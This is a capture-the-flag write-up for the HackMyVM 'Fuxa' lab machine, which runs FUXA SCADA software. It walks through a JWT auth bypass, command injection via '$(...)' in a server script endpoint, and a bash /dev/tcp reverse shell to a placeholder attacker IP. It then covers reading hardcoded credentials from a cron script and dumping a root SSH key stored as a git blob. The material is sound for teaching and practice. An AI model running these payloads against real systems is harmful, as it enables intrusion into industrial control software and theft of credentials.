# Fuxa - HackMyVM Writeup

**Platform:** HackMyVM
**Target OS:** Debian 13, running FUXA SCADA/HMI software
**Attacker:** EndeavourOS, VirtualBox host-only network

---

## recon

found the target on the host-only subnet with a basic sweep:
```bash
sudo nmap -sn 172.16.63.0/24
```

full tcp port sweep, only two ports open:
```bash
sudo nmap -p- -T4 172.16.63.128
```
```
22/tcp   open  ssh
80/tcp   open  http   (apache proxying FUXA on 1881)
```

version scan:
```bash
sudo nmap -sC -sV -p 22,80 172.16.63.128
```

tcp alone didnt say much. the box name was the actual hint, "Fuxa" points straight at the FUXA SCADA/HMI software itself, not just a generic web app sitting on top of it.

---

## foothold, auth bypass + command injection

had devtools open while poking around the frontend and noticed a bunch of heartbeat requests firing repeatedly against the api. that pattern felt off so i went looking for known FUXA vulns around it and found **CVE-2026-25893**, which lined up with the theory forming from the heartbeat traffic, a jwt could be obtained without real creds.

confirmed it on the live target. hitting `POST /api/signin` directly didnt return the "unauthorized" json i expected, it just returned the normal FUXA loading page instead. so the auth flow wasnt actually gating anything properly.

from there i pivoted to `/api/project`. honestly dont fully remember the exact reasoning at the time (some of this happened in a separate claude code session that lost context), but it makes sense in hindsight since `/api/project` is where FUXA dumps a big chunk of the app's internal state in one response, natural place to poke once auth is bypassed.

with a working guest jwt in hand, pulled the project definition:
```bash
curl -s -H "x-access-token: <guest-jwt>" http://172.16.63.128/api/project | python3 -m json.tool
```

grepped the response for `code` fields and found FUXA's server-side scripts sitting right there, readable through the api:
```json
{
  "id": "s_maint_preview_bundle",
  "name": "asset_cache_preview",
  "code": "const { execSync } = require('child_process'); const query = (pattern && pattern.value !== undefined) ? String(pattern.value) : String(pattern || ''); return execSync(`/bin/sh -c \"find /opt/fuxa/_images -maxdepth 2 -type f | grep -i ${query}\"`, { encoding: 'utf8' });",
  "parameters": [{ "name": "pattern", "type": "value", "value": "png" }],
  "mode": "SERVER"
}
```

this script interpolates `pattern.value` straight into a shell command string. classic command injection via template literal. it sits inside double quotes which normally blocks most shell metacharacters, but not `$(...)` command substitution.

### building the actual request

had to reverse engineer the correct `/api/runscript` body shape by reading error messages and cross referencing a public FUXA rce poc for a related cve. turns out the body needs to be nested:
```json
{
  "params": {
    "script": {
      "id": "s_maint_preview_bundle",
      "name": "s_maint_preview_bundle",
      "mode": "SERVER",
      "code": "<original script code, verbatim>",
      "parameters": [
        { "name": "pattern", "type": "value", "value": "<injection>" }
      ]
    }
  }
}
```

### the actual injection

first try was `$(whoami)`, it executed but nothing came back. turns out the substitution result becomes the grep pattern, not the response body, so output only shows up if grep happens to match something.

the fix was redirecting to stderr instead, since `$()` only captures stdout, sending the output to stderr lets it escape via the `stderr` field the endpoint actually returns:
```
pattern.value = "$(whoami 1>&2)"
```
confirmed code exec as **www-data**.

### stabilizing a shell

multi-line output (like `ls -la`) broke the outer `sh -c "..."` call since dash treats embedded newlines as command separators. good lesson in why single-line output matters for this style of injection.

escalated to a full reverse shell (dash doesnt support bash's `/dev/tcp`, so wrapped it in an explicit bash call):
```
pattern.value = "$(bash -c 'bash -i >& /dev/tcp/<attacker-ip>/4444 0>&1')"
```
with a listener up:
```bash
nc -lvnp 4444
```

got a shell as www-data. upgraded to a real tty:
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## enumeration as www-data

```bash
cat /etc/passwd
```
found `git:x:1001:1001:Git:/home/git:/bin/bash`, the only non-service account with a real shell, sitting on top of what turned out to be the FUXA source repo itself.

standard privesc checks (suid, capabilities, writable root-owned files) all came back clean. this box's privesc path was thematic, not a generic linux misconfig.

### the actual lead, cron

```bash
cat /etc/crontab
ls -la /etc/cron.d/
```
found a custom entry, didnt match the stock debian defaults sitting next to it:
```
* * * * * git /opt/fuxa/FUXA/server/scripts/local-sync.sh >/dev/null 2>&1
```
running every minute as git.

```bash
cat /opt/fuxa/FUXA/server/scripts/local-sync.sh
```
```bash
GIT_USER="git"
GIT_PASS="wi3fw39w0j12e"
...
sshpass -p "$GIT_PASS" ssh git@127.0.0.1 "..."
```
hardcoded plaintext creds for the git linux account, sitting right there.

```bash
ssh git@172.16.63.128
# password: wi3fw39w0j12e
```

**user flag captured** (`~/user.txt`).

---

## privesc, git to root

`sudo -l` confirmed no sudo rights. suid/capabilities came back clean again as git.

checked `/usr/local/bin/` for other custom scripts (found via a `theme-refresh` reference in the cron script that turned out to be a dead end placeholder):
```bash
ls -la /usr/local/bin/
cat /usr/local/bin/cache-snapshot
```

```bash
#!/bin/bash
STORE="/opt/.cache-loader/state"
MAP="$STORE/.slots/$NS"
ref="$(awk -v s="$SLOT" '$1==s{print $2}' "$MAP" | tail -n 1)"
case "$ACTION" in
  dump)
    GIT_DIR="$STORE" /usr/bin/git cat-file blob "$ref"
    ;;
  ...
esac
```

this script works on a bare git repo (`/opt/.cache-loader/state`) owned `root:git`, group readable. so the actual privilege boundary here was git's group membership, not sudo, not suid.

```bash
cat /opt/.cache-loader/state/.slots/icons     # slot to git object hash mapping
cache-snapshot dump icons stable              # dumps the blob via git cat-file
```

the dumped blob was a raw openssh private key, stored as a git object instead of a normal file. would never have shown up in a normal `find -name id_rsa` sweep.

```bash
cache-snapshot dump icons stable > /tmp/id_rsa
chmod 600 /tmp/id_rsa
ssh -i /tmp/id_rsa root@127.0.0.1
```

**root achieved. root flag captured** (`/root/root.txt`).

---

## full chain summary

| stage | vector |
|---|---|
| foothold | jwt auth bypass, guest token |
| rce | command injection in `/api/runscript` via template literal |
| output exfil | stderr redirection (`1>&2`) to get around `$()`'s stdout only capture |
| shell stabilization | `bash -c` wrapper since dash cant do `/dev/tcp` |
| user to git | hardcoded ssh password in a root scheduled, git owned cron script |
| git to root | group readable bare git repo storing a private key as a git blob, pulled with a custom `git cat-file` wrapper |

## lessons learned

- command injection inside double quoted shell strings is still exploitable via `$(...)`, quotes block metacharacters, not substitution.
- `$()` only captures stdout, stderr redirection is a solid side channel when a tool doesnt return real output directly.
- multi-line command output can break single-line `sh -c "..."` injection, newlines act as command separators in dash.
- cron entries that dont match the os's stock job list are a strong signal of custom/vulnerable automation. worth diffing `/etc/cron.d/` against a known clean debian install mentally.
- sensitive data can hide inside git object storage (blobs) instead of normal files. file based searches wont find it, you need to know to check `.git`/bare repo internals directly.
- group ownership (`root:git`) can be the actual privilege boundary, separate from suid, sudo, or capabilities. always check group membership implications too.
